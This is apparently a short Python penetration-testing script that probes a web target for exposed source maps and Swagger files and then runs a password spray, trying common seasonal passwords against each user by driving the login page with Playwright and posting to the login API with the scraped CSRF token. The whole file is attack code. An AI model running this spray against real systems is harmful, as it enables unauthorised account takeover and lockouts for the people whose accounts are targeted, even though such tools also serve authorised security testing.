import requests
from playwright.sync_api import sync_playwright

HEADERS = {"User-Agent": "artex-auth-pentest"}
PASSWORDS = ["Summer2026!", "Winter2026!", "Admin123!"]

def probe_artifacts(base_url):
    requests.get(f"{base_url}/static/js/app.js.map", headers=HEADERS, timeout=5)
    requests.get(f"{base_url}/swagger/v1/swagger.json", headers=HEADERS, timeout=5)

def run_login_spray(target_url, users):
    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True)
        page = browser.new_page()
        page.set_extra_http_headers(HEADERS)
        for user in users:
            for pwd in PASSWORDS:
                page.goto(target_url)
                csrf = page.locator("input[name='csrf_token']").get_attribute("value")
                page.fill("input[type='password']", pwd)
                page.click("button[type='submit']")
                resp = page.request.post(f"{target_url}/api/login", data={"user": user, "password": pwd, "csrf": csrf})
                if resp.status == 401:
                    continue
        browser.close()
